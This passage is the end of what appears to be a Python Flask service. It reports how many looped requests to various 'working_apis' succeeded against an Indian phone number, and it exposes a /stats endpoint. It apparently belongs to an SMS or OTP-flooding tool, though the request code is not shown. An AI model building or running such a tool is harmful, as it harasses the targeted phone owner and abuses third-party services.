    return jsonify({"phone": "+91"+phone, "cat": cat, "requested_loops": count,
                   "total_hits": len(res), "successful": len(ok),
                   "success_rate": f"{len(ok)/len(res)*100:.1f}%" if res else "0%",
                   "working_apis": sorted({r["api"] for r in ok}),
                   "details": res})

@app.route("/stats")
def stats():
    with _stats_lock:
        s = dict(STATS)
    return jsonify(s)

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 8080)))
